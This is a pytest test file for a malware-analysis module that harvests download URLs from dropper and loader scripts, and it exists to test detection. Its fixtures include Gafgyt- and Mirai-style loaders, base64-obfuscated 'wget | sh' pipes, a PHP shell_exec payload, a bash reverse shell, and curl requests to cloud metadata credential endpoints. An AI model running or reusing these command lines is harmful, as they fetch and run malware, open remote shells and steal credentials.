"""Download-command harvesting (no AssemblyLine runtime)."""

import re
from urllib.parse import urlparse

import pytest

from dropperurls.analysis import (
    ARCH_OR_HASH_RE,
    DECODED,
    LITERAL,
    MAX_EXPANSIONS_PER_LINE,
    RAW_TCP,
    SCHEMELESS,
    VARIABLE,
    expand,
    find_downloads,
    harvest,
    host_of,
    is_http,
    is_local_host,
    multi_stage,
    variable_values,
)

IP = "198.51.100.61"
NAMES = ["7007c2", "414b84", "f73a42", "4ec6b1", "908942", "0a7340",
         "105c31", "fac127", "e6e1b3", "30519e", "c8c36b", "4e1b69"]
# The shape of a real Gafgyt multi-architecture loader.
GAFGYT = ("#!/bin/bash\n" + "\n".join(
    f"wget http://{IP}/{n}; curl -O http://{IP}/{n}; chmod 777 {n}; ./{n} bc; rm -rf {n}; rm -rf {n}.1"
    for n in NAMES) + "\n").encode()

EDGE = b"""#!/bin/sh
busybox wget http://192.0.2.19:8080/arm7 -O - > arm7
tftp -g -r mips.bin 192.0.2.5
tftp 192.0.2.6 -c get sh4.bin
curl --silent https://cdn.example.net/stage2.elf -o s2
certutil -urlcache -split -f http://198.51.100.4/a.exe
powershell -c "IWR http://203.0.113.9/p.ps1 -OutFile p.ps1"
echo "http://not-a-download.example.com/ignored"
# curl http://commented-out.example.org/x
"""


def test_gafgyt_loader_urls():
    found, tools = harvest(GAFGYT)
    assert len(found) == 12
    assert all(urlparse(u).hostname == IP for u in found)
    assert all(re.fullmatch(r"/[0-9a-f]{6}", urlparse(u).path) for u in found)  # extensionless paths kept
    assert all({"wget", "curl"} <= cmds for cmds in found.values())
    assert not any(u.endswith((";", ",", "'", '"')) for u in found)
    assert tools == {"wget", "curl"}


@pytest.mark.parametrize("url", [
    "http://192.0.2.19:8080/arm7",          # busybox wget with a port
    "tftp://192.0.2.5/mips.bin",              # tftp -g -r: no URL in the script, synthesised
    "tftp://192.0.2.6/sh4.bin",               # tftp <host> -c get
    "https://cdn.example.net/stage2.elf",
    "http://198.51.100.4/a.exe",             # certutil
    "http://203.0.113.9/p.ps1",              # PowerShell IWR
    "http://commented-out.example.org/x",    # commented-out download commands count by design
])
def test_edge_cases_are_harvested(url):
    assert url in harvest(EDGE)[0]


def test_url_without_a_download_command_is_ignored():
    assert "http://not-a-download.example.com/ignored" not in harvest(EDGE)[0]


def test_benign_script_yields_nothing():
    assert harvest(b"#!/bin/sh\necho hello\nls -la /tmp\ncat /etc/hostname\n") == ({}, set())


def test_urls_keep_first_appearance_order():
    found, _ = harvest(b"wget http://b.example/2\ncurl http://a.example/1\nwget http://b.example/2\n")
    assert list(found) == ["http://b.example/2", "http://a.example/1"]


@pytest.mark.parametrize("url,expected", [
    (f"http://{IP}/x", (IP, True)), ("https://cdn.example.net/a", ("cdn.example.net", False)),
    ("http:///nohost", (None, False)), ("http://[::1/bad", (None, False)),
    ("http://127.0.0.1/health", ("127.0.0.1", True)), ("http://localhost:8080/", ("localhost", False)),
])
def test_host_of(url, expected):
    assert host_of(url) == expected


@pytest.mark.parametrize(
    "url,expected", [("http://x", True), ("HTTPS://x", True), ("tftp://x/y", False), ("ftp://x", False)]
)
def test_is_http(url, expected):
    assert is_http(url) is expected


# ---- find_downloads: variables, encodings, raw sockets --------------------------------------

ARCH_LOADER = b"""CB=http://198.51.100.70
case "$(uname -m)" in
  aarch64|arm64) BIN=sysmon-arm.gz ;;
  *) BIN=sysmon.gz ;;
esac
wget -q -O "$D/.r" "$CB/$BIN"
python3 -c "import urllib.request;urllib.request.urlopen('$CB/$BIN')"
"""


def downloads(script: bytes) -> dict[str, tuple[str, bool]]:
    return {url: (d.how, d.fetchable) for url, d in find_downloads(script)[0].items()}


def test_variables_resolve_per_case_branch():
    found, tools = find_downloads(ARCH_LOADER)
    assert {u: d.how for u, d in found.items()} == {
        "http://198.51.100.70/sysmon-arm.gz": VARIABLE, "http://198.51.100.70/sysmon.gz": VARIABLE}
    assert all(d.commands == {"wget", "urlopen"} for d in found.values())  # the Python fallback counts too
    assert tools == {"wget", "urlopen"}


@pytest.mark.parametrize("script,url,how", [
    (b"wget ${HOST:-http://198.51.100.9}/x.sh\n", "http://198.51.100.9/x.sh", VARIABLE),
    (b'URL=http://198.51.100.13/z.sh wget "$URL"\n',
     "http://198.51.100.13/z.sh", LITERAL),  # assignment line holds the URL
    (b'export U="http://198.51.100.15"\ncurl -fsSL $U/i.sh | sh\n', "http://198.51.100.15/i.sh", VARIABLE),
    (b"wget${IFS}http://198.51.100.3/a.sh\n", "http://198.51.100.3/a.sh", LITERAL),
    (b"wget $(echo aHR0cDovLzE5OC41MS4xMDAuNC9iLnNo | base64 -d)\n", "http://198.51.100.4/b.sh", DECODED),
    (b"curl $(printf '\\x68\\x74\\x74\\x70\\x3a\\x2f\\x2f\\x31\\x39\\x38\\x2e"
     b"\\x35\\x31\\x2e\\x31\\x30\\x30\\x2e\\x35\\x2f\\x63')\n",
     "http://198.51.100.5/c", DECODED),
    (b"wget $'\\x68ttp://198.51.100.6/d'\n", "http://198.51.100.6/d", DECODED),
    (b"echo d2dldCBodHRwOi8vMTk4LjUxLjEwMC43L2Uuc2ggLU8tIHwgc2g= | base64 -d | sh\n",
     "http://198.51.100.7/e.sh", DECODED),
    (b'<?php shell_exec(base64_decode("d2dldCBodHRwczovLzE5OC41MS4xMDAuMjUvc2gg'
     b'LU8gb3V0X3NoOyBjaG1vZCAreCBvdXRfc2g7IHNoIG91dF9zaDsgcm0gLXJmIG91dF9zaA==")); ?>\n',
     "https://198.51.100.25/sh", DECODED),
    (b"wget 198.51.100.8/f\n", "http://198.51.100.8/f", SCHEMELESS),
    (b"busybox wget 198.51.100.8:8080/g\n", "http://198.51.100.8:8080/g", SCHEMELESS),
    (b'exec 3<>/dev/tcp/198.51.100.10/80\necho -e "GET /h HTTP/1.0\\r\\n\\r\\n" >&3\n',
     "http://198.51.100.10/h", RAW_TCP),
    (b'exec 3<>/dev/tcp/198.51.100.10/8080\nprintf "GET /h HTTP/1.1\\r\\n" >&3\n',
     "http://198.51.100.10:8080/h", RAW_TCP),
])
def test_each_technique(script, url, how):
    assert downloads(script).get(url) == (how, True)


def test_reverse_shell_is_not_a_download():
    assert downloads(b"bash -i >& /dev/tcp/198.51.100.11/4444 0>&1\n") == {}


def test_scheme_is_only_added_on_download_lines():
    assert downloads(b"echo 198.51.100.8/f\nping 198.51.100.8\n") == {}


def test_unresolved_variables_are_never_invented():
    found = downloads(b'wget "$URL/x"\nwget -O- http://198.51.100.12/$(uname -m)\n')
    # The literal URL is still reported (its host is an indicator) but is not fetchable.
    assert found == {"http://198.51.100.12/$(uname": (LITERAL, False)}


def test_literal_urls_keep_their_previous_behaviour():
    found, _ = find_downloads(GAFGYT)
    assert set(found) == set(harvest(GAFGYT)[0]) and all(d.how == LITERAL for d in found.values())


def test_expansion_is_bounded():
    values = variable_values(b"".join(b"A=v%d\n" % i for i in range(20)) + b"".join(b"B=w%d\n" % i for i in range(20)))
    assert len(values[b"A"]) == 8
    assert len(expand(b"wget http://x/$A/$B/$A", values)) == MAX_EXPANSIONS_PER_LINE


def test_decoding_depth_is_bounded():
    import base64
    script = b"wget http://198.51.100.20/deep\n"
    for _ in range(4):
        script = b"echo " + base64.b64encode(script) + b" | base64 -d | sh\n"
    assert "http://198.51.100.20/deep" not in downloads(script)  # four layers exceed the two-layer limit


@pytest.mark.parametrize("script,url", [
    # The shell drops a backslash before an ordinary character: the real hosts are c2.example.net / dl.example.org.
    (b"curl -fsSL http://c2.ex\\am\\ple.net/x/run.sh | bash\n", "http://c2.example.net/x/run.sh"),
    (b"echo Y3VybCAtZnNTTCBodHRwOi8vZGwuXGV4XGFtcGxlLm9yZy94L3J1bi5zaAo=|base64 -d|bash\n",
     "http://dl.example.org/x/run.sh"),
])
def test_backslashes_inserted_into_urls_are_removed(script, url):
    found = downloads(script)
    assert found == {url: (DECODED, True)}  # and no cut-off fragment like http://c2.ex


def test_a_real_trailing_escape_still_ends_the_url():
    found = downloads(b'echo -e "wget http://198.51.100.1/a\\n" > run.sh\n')
    assert found == {"http://198.51.100.1/a": (LITERAL, True)}


@pytest.mark.parametrize("script", [
    # sed patterns that escape slashes: legitimate, not evasion (both from real system scripts)
    b"FINAL_URL=\"$(grep OK t | sed -n 's/.*\\:\\([0-9]\\+\\).*/https:\\/\\/pastebin.ca\\/\\1/p')\"\nwget -q https://www.pastebin.ca/x\n",
    b"PWFILTER='s/\\(ftp:\\/\\/.*\\):.*@/\\1:*******@/g'\nftp -n host\n",
])
def test_sed_patterns_are_not_evasion(script):
    assert not any(d.how == DECODED for d in find_downloads(script)[0].values())
    assert "ftp://.*" not in find_downloads(script)[0]


def test_one_stray_backslash_is_not_enough():
    found = downloads(b"curl http://a.example/x\\y.sh | sh\n")
    assert not any(how == DECODED for how, _ in found.values())


def test_urls_need_a_real_host():
    assert downloads(b"curl ftp://.* | sh\ncurl http://-bad/x\n") == {}


def test_single_label_hosts_and_invalid_addresses_are_ignored():
    script = b"curl http://b\ncurl http://999.999.999.999/x\ncurl http://example.123/x\ncurl http://-bad/x\n"
    assert downloads(script) == {}


def test_loopback_link_local_and_metadata_hosts_are_kept_for_the_table():
    script = (
        b"curl http://127.0.0.1/health\nwget http://localhost/x\n"
        b"curl -s http://169.254.169.254/latest/meta-data/iam/security-credentials/\n"
        b"wget http://0.0.0.0/x\nwget http://metadata.google.internal/computeMetadata/v1/\n"
    )
    assert set(downloads(script)) == {
        "http://127.0.0.1/health", "http://localhost/x",
        "http://169.254.169.254/latest/meta-data/iam/security-credentials/", "http://0.0.0.0/x",
        "http://metadata.google.internal/computeMetadata/v1/",
    }


def test_unresolved_variable_suffixes_are_not_truncated_Into_fetchable_urls():
    script = b"wget http://198.51.100.7/bins/mirai.$ARCH\nwget 198.51.100.7/$UNK\n"
    found = downloads(script)
    assert found == {"http://198.51.100.7/bins/mirai.$ARCH": (LITERAL, False)}


def test_for_loop_architectures_and_repeated_variables_expand():
    script = (
        b"C2=http://198.51.100.9\n"
        b"for arch in x86 arm5 arm7 mips mpsl ppc sh4 m68k spc i686 aarch64 x86_64 arc *.sh {a,b} # archs\n"
        b"do\n"
        b"  wget $C2/bins/$arch -O $arch; chmod +x $arch; ./$arch; rm $arch\n"
        b"done\n"
    )
    found = downloads(script)
    assert len(found) == 13
    assert found["http://198.51.100.9/bins/aarch64"] == (VARIABLE, True)


def test_ansi_colour_and_json_newline_escapes_do_not_corrupt_urls():
    ansi = b'echo -e "Install with: wget http://get.example.com/i.sh\\033[0m"\n'
    assert downloads(ansi) == {"http://get.example.com/i.sh": (LITERAL, True)}
    ansi_e = b'echo -e "Install with: wget http://get.example.com/i.sh\\e[0m"\n'
    assert downloads(ansi_e) == {"http://get.example.com/i.sh": (LITERAL, True)}
    json_doc = b'{"cmd": "curl", "doc": "https://example.org/\\n\\nmyURL.port"}\n'
    assert downloads(json_doc) == {"https://example.org/": (LITERAL, True)}
    escaped_t = b"curl -fsSL http://c2.exa\\mple.ne\\t/x | sh\n"
    assert downloads(escaped_t) == {"http://c2.example.net/x": (DECODED, True)}


def test_tftp_strips_trailing_semicolon():
    assert "tftp://192.0.2.6/sh4.bin" in harvest(b"tftp 192.0.2.6 -c get sh4.bin; sh sh4.bin\n")[0]


@pytest.mark.parametrize("script", [
    b"wget http://1\\98.5\\1.100.7/x -O- | sh\n",
    b"wget http://1\\98.5\\1.100.7/x\n",
    b"curl http://19\\8.5\\1.100.7/x | sh\n",
])
def test_backslashes_before_digits_are_removed(script):
    assert downloads(script) == {"http://198.51.100.7/x": (DECODED, True)}


def test_octal_escapes_and_a_single_backslash_before_a_digit_stay_literal():
    # \033 ends the URL (an ANSI colour code), and one stray backslash is not enough to rewrite it
    assert downloads(b'echo -e "wget http://get.example.com/i.sh\\033[0m"\n') == {
        "http://get.example.com/i.sh": (LITERAL, True)}
    assert not any(how == DECODED for how, _ in downloads(b"wget http://198.51.100.7/a\\1b\n").values())


def test_an_environment_variable_with_an_empty_default_does_not_become_an_empty_path_segment():
    script = b'OS=debian\nVERSION="${VERSION_ID:-}"\nwget https://pkgs.example.com/$OS/$VERSION/installer-supported\n'
    found = downloads(script)
    assert not any(how == VARIABLE for how, _ in found.values())
    assert "https://pkgs.example.com/debian//installer-supported" not in found
    # a non-empty default is still used
    assert downloads(b"wget ${HOST:-http://198.51.100.9}/x.sh\n")["http://198.51.100.9/x.sh"] == (VARIABLE, True)


@pytest.mark.parametrize("name,script", [
    ("whitespace steganography", b"$_=<<'';y;\\r\\n;;d;\n" + b" \t  \t\t \n" * 20000),
    ("one huge whitespace line", b" " * 200000 + b"\n"),
    ("many semicolons", b";" * 200000),
    ("repeated download words", b"wget " * 40000),
    ("repeated assignments", b"A=" * 100000),
    ("repeated for loops", b"for a in " * 20000),
    ("for loop with long spaces", b"for a in x" + b" " * 30000 + b"y\n"),
    ("repeated schemes", b"wget http://" * 20000),
    ("repeated dev tcp", b"/dev/tcp/198.51.100.4/80\n" * 20000),
    ("repeated variables", b"wget http://h/$A$A$A$A$A$A$A$A\n" * 5000),
])
def test_pathological_files_are_analysed_quickly(name, script):
    import time
    start = time.monotonic()
    find_downloads(script)
    assert time.monotonic() - start < 5, name


@pytest.mark.parametrize("urls,expected", [
    # one payload per architecture on a bare IP: the loader pattern
    (["http://198.51.100.9/x86", "http://198.51.100.9/arm7", "http://198.51.100.9/mips"], ("198.51.100.9", "", 3)),
    # a domain with extensionless names counts too
    (["http://c2.example/a/x86", "http://c2.example/a/arm", "http://c2.example/a/mips"], ("c2.example", "/a", 3)),
    # an IP host counts even when the payloads have extensions
    (["http://198.51.100.9/a.sh", "http://198.51.100.9/b.sh", "http://198.51.100.9/c.sh"], ("198.51.100.9", "", 3)),
    # an installer: ordinary extensions on a domain
    (["https://dl.example/linux/a.gpg", "https://dl.example/linux/b.gpg", "https://dl.example/linux/c.deb"], None),
    # numeric issue URLs, dates or plain words on a domain are not architecture payloads
    (["https://github.com/example/repo/issues/1", "https://github.com/example/repo/issues/2",
      "https://github.com/example/repo/issues/3"], None),
    (["https://dl.example/p/20260101", "https://dl.example/p/20260102", "https://dl.example/p/20260103"], None),
    (["https://dl.example/p/facade", "https://dl.example/p/decade", "https://dl.example/p/accede"], None),
    # hex hash payload names (digits + hex letters) on a domain count
    (["http://c2.example/a/7007c2", "http://c2.example/a/414b84", "http://c2.example/a/f73a42"],
     ("c2.example", "/a", 3)),
    # several hosts, none with three
    (["http://a.example/x86", "http://b.example/arm", "http://c.example/mips"], None),
    # same host but different directories
    (["http://dl.example/a/x86", "http://dl.example/b/arm", "http://dl.example/c/mips"], None),
    (["http://198.51.100.9/x", "http://198.51.100.9/y"], None),
    ([], None),
])
def test_multi_stage(urls, expected):
    assert multi_stage(urls) == expected


@pytest.mark.parametrize("name", [
    "x86", "x86_64", "i686", "amd64", "arm", "arm5", "arm7", "armv7l", "armv6l", "aarch64", "mips", "mpsl", "ppc",
    "sh4", "m68k", "spc", "arc", "linux-amd64", "bot.arm", "mirai.arm7", "bot_x86_64", "x86.bin",
    "7007c2", "414b84", "f73a42", "0a7340", "30519e",
])
def test_payload_names_match(name):
    assert ARCH_OR_HASH_RE.fullmatch(name)


@pytest.mark.parametrize("name", [
    "arc-theme", "arc-icons", "arc-2", "risc-v", "README", "docs", "install.sh", "facade", "decade", "accede",
    "dec2024", "deadbeef", "20260101", "issues", "readme-arm-notes", "tool.tar.gz",
])
def test_ordinary_names_do_not_match(name):
    assert not ARCH_OR_HASH_RE.fullmatch(name)


def test_multi_stage_needs_architecture_names_not_themes():
    themes = [f"https://dl.example/themes/{n}" for n in ("arc-theme", "arc-icons", "docs")]
    assert multi_stage(themes) is None
    assert multi_stage([f"https://dl.example/bin/{n}" for n in ("bot.arm", "bot.mips", "bot.x86")]) is not None


def test_local_hosts_are_not_download_targets():
    urls = [f"http://127.0.0.1/{n}" for n in ("x86", "arm", "mips")]
    assert multi_stage(urls) is None


@pytest.mark.parametrize("host,expected", [
    ("127.0.0.1", True), ("127.8.8.8", True), ("::1", True), ("169.254.169.254", True), ("0.0.0.0", True),
    ("localhost", True), ("app.localhost", True), ("metadata.google.internal", True), ("100.100.100.200", True),
    ("fd00:ec2::254", True),
    ("198.51.100.7", False), ("203.0.113.5", False), ("192.0.2.1", False), ("example.com", False),
    ("notlocalhost.example", False),
])
def test_is_local_host(host, expected):
    assert is_local_host(host) is expected
